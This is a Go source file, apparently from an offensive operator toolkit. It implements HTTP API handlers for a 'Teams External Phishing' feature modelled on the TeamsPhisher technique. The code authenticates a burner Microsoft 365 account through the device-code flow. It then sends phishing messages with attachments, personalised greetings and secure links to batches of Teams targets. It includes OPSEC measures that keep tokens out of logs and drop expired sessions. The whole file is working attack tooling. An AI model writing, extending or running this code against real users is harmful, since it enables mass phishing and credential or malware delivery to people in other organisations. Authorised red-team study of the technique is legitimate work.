package main

// HTTP API for the Teams External Phishing card (Tools ▾ → 💬 Teams Phishing).
// A Go-native reimplementation of the Octoberfest7/TeamsPhisher technique
// (T1566.001/.002 over the Microsoft Teams external-messaging channel), driven
// against the Microsoft Graph API via pkg/teamsphish.
//
// Like the Initial Access / Recon / VersionChecker cards this is an OPERATOR-SIDE
// capability: it authenticates as the operator's own (burner) licensed M365
// account through the OAuth 2.0 device-code flow and phones home to Microsoft —
// nothing is dispatched to a peer, and it is NOT a peer command (no repl /
// helpLine / peerCommands / wire surfaces apply). The bearer token lives ONLY in
// the in-memory session below: it is never serialised to the browser, written to
// disk, placed on argv, or recorded in the audit log (OPSEC: quiet/redacted).
//
// Auth is two-step and stateful, so unlike the stateless payload builders this
// module keeps a small session registry: auth/start begins a device-code flow
// and background-polls for the token; the operator completes it in a browser;
// send/preview then reference the session id.

import (
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"net/http"
	"strings"
	"sync"
	"time"

	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/teamsphish"
)

// tpSession is one device-code auth flow and (once complete) its authenticated
// Graph client. The token is inside cl and is never exposed.
type tpSession struct {
	id        string
	mu        sync.Mutex
	auth      *teamsphish.DeviceAuth
	cl        *teamsphish.Client
	meUPN     string
	ready     bool
	err       string
	createdAt time.Time
	cancel    context.CancelFunc
}

func (s *tpSession) snapshot() (ready bool, upn, errStr string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.ready, s.meUPN, s.err
}

func (s *tpSession) client() *teamsphish.Client {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.cl
}

type tpRegistry struct {
	mu       sync.Mutex
	sessions map[string]*tpSession
}

var teamsPhishSessions = &tpRegistry{sessions: map[string]*tpSession{}}

const tpSessionTTL = 30 * time.Minute

func (r *tpRegistry) add(s *tpSession) {
	r.mu.Lock()
	defer r.mu.Unlock()
	// Opportunistic sweep of expired sessions (leave-no-trace; tokens dropped).
	for id, old := range r.sessions {
		if time.Since(old.createdAt) > tpSessionTTL {
			if old.cancel != nil {
				old.cancel()
			}
			delete(r.sessions, id)
		}
	}
	r.sessions[s.id] = s
}

func (r *tpRegistry) get(id string) *tpSession {
	r.mu.Lock()
	defer r.mu.Unlock()
	return r.sessions[id]
}

func newTPSessionID() string {
	var b [8]byte
	_, _ = rand.Read(b[:])
	return hex.EncodeToString(b[:])
}

// GET /api/teamsphish/info → capability metadata for the card.
func handleTeamsPhishInfo(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		writeErr(w, http.StatusMethodNotAllowed, "GET")
		return
	}
	writeJSON(w, map[string]interface{}{
		"techniques": teamsphish.Techniques(),
		"restgaps":   teamsphish.RestGaps(),
		"clientId":   teamsphish.DefaultClientID,
	})
}

// POST /api/teamsphish/auth/start  { clientId?, tenant? }
//
//	→ { sessionId, userCode, verificationUri, message, expiresIn }
//
// Begins a device-code flow and background-polls for the token. The operator
// visits verificationUri, enters userCode, and completes MFA; the session flips
// to ready once the token arrives.
func handleTeamsPhishAuthStart(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeErr(w, http.StatusMethodNotAllowed, "POST")
		return
	}
	var body struct {
		ClientID string `json:"clientId"`
		Tenant   string `json:"tenant"`
	}
	if err := decodeBody(r, &body); err != nil {
		writeErr(w, http.StatusBadRequest, "invalid JSON: "+err.Error())
		return
	}
	opts := teamsphish.Options{ClientID: strings.TrimSpace(body.ClientID), Tenant: strings.TrimSpace(body.Tenant)}

	da, err := teamsphish.StartDeviceCode(r.Context(), opts)
	if err != nil {
		writeErr(w, http.StatusBadGateway, "device-code start failed: "+err.Error())
		return
	}

	ctx, cancel := context.WithTimeout(context.Background(), tpSessionTTL)
	s := &tpSession{id: newTPSessionID(), auth: da, createdAt: time.Now(), cancel: cancel}
	teamsPhishSessions.add(s)

	// Background-poll; the browser polls /auth/status for the flip to ready.
	go func() {
		cl, err := teamsphish.PollToken(ctx, opts, da)
		s.mu.Lock()
		defer s.mu.Unlock()
		if err != nil {
			s.err = err.Error()
			return
		}
		s.cl = cl
		if me, err := cl.Me(ctx); err == nil {
			s.meUPN = me.UPN
		}
		s.ready = true
	}()

	writeJSON(w, map[string]interface{}{
		"sessionId":       s.id,
		"userCode":        da.UserCode,
		"verificationUri": da.VerificationURI,
		"message":         da.Message,
		"expiresIn":       da.ExpiresIn,
	})
}

// GET /api/teamsphish/auth/status?id=<sessionId>
//
//	→ { state: pending|ready|error, me?, error? }
func handleTeamsPhishAuthStatus(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		writeErr(w, http.StatusMethodNotAllowed, "GET")
		return
	}
	s := teamsPhishSessions.get(strings.TrimSpace(r.URL.Query().Get("id")))
	if s == nil {
		writeErr(w, http.StatusNotFound, "unknown session")
		return
	}
	ready, upn, errStr := s.snapshot()
	state := "pending"
	if errStr != "" {
		state = "error"
	} else if ready {
		state = "ready"
	}
	writeJSON(w, map[string]interface{}{"state": state, "me": upn, "error": errStr})
}

// POST /api/teamsphish/send
//
//	{ sessionId, targets:[..], message, greeting?, personalize?, secureLink?,
//	  removeTarget?, previewOnly?, attachmentB64?, attachmentName?, delayMs? }
//	→ { ok, results:[{target, exists, delivered, chatId?, error?}] }
func handleTeamsPhishSend(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		writeErr(w, http.StatusMethodNotAllowed, "POST")
		return
	}
	var body struct {
		SessionID      string   `json:"sessionId"`
		Targets        []string `json:"targets"`
		Message        string   `json:"message"`
		Greeting       string   `json:"greeting"`
		Personalize    bool     `json:"personalize"`
		SecureLink     bool     `json:"secureLink"`
		RemoveTarget   bool     `json:"removeTarget"`
		PreviewOnly    bool     `json:"previewOnly"`
		AttachmentB64  string   `json:"attachmentB64"`
		AttachmentName string   `json:"attachmentName"`
		DelayMs        int      `json:"delayMs"`
	}
	if err := decodeBody(r, &body); err != nil {
		writeErr(w, http.StatusBadRequest, "invalid JSON: "+err.Error())
		return
	}
	s := teamsPhishSessions.get(strings.TrimSpace(body.SessionID))
	if s == nil {
		writeErr(w, http.StatusNotFound, "unknown session")
		return
	}
	ready, _, errStr := s.snapshot()
	if errStr != "" {
		writeErr(w, http.StatusBadGateway, "auth failed: "+errStr)
		return
	}
	if !ready {
		writeErr(w, http.StatusConflict, "device-code flow not complete yet — finish sign-in first")
		return
	}
	cl := s.client()
	if cl == nil {
		writeErr(w, http.StatusConflict, "no authenticated client")
		return
	}

	// Clean the target list.
	targets := make([]string, 0, len(body.Targets))
	for _, t := range body.Targets {
		if t = strings.TrimSpace(t); t != "" {
			targets = append(targets, t)
		}
	}
	if len(targets) == 0 {
		writeErr(w, http.StatusBadRequest, "no targets")
		return
	}

	var attach []byte
	if strings.TrimSpace(body.AttachmentB64) != "" {
		dec, err := base64.StdEncoding.DecodeString(strings.TrimSpace(body.AttachmentB64))
		if err != nil {
			writeErr(w, http.StatusBadRequest, "attachment is not valid base64: "+err.Error())
			return
		}
		attach = dec
	}

	opts := teamsphish.SendOptions{
		Targets:           targets,
		Message:           body.Message,
		Greeting:          body.Greeting,
		Personalize:       body.Personalize,
		SecureLink:        body.SecureLink,
		RemoveTarget:      body.RemoveTarget,
		PreviewOnly:       body.PreviewOnly,
		Attachment:        attach,
		AttachmentB64Name: strings.TrimSpace(body.AttachmentName),
		Delay:             time.Duration(body.DelayMs) * time.Millisecond,
	}

	// Graph calls can be slow across a batch; give them room but bound it.
	ctx, cancel := context.WithTimeout(r.Context(), 5*time.Minute)
	defer cancel()
	results, err := cl.Send(ctx, opts)
	if err != nil {
		writeErr(w, http.StatusBadGateway, err.Error())
		return
	}

	// Audit: record only non-secret metadata (target count, mode). The token,
	// message body, and attachment bytes never touch the log.
	delivered := 0
	for _, res := range results {
		if res.Delivered {
			delivered++
		}
	}
	if !body.PreviewOnly {
		if auditLog != nil {
			label := fmt.Sprintf("teamsphish %d target(s), %d delivered", len(targets), delivered)
			auditLog.Log(audit.EventExternalTool, "", label, "T1566.002 Teams external phishing")
		}
		recordLoudOp(fmt.Sprintf("sent Teams external phishing to %d target(s) (T1566.001/.002), %d delivered", len(targets), delivered))
	}

	writeJSON(w, map[string]interface{}{"ok": true, "results": results})
}
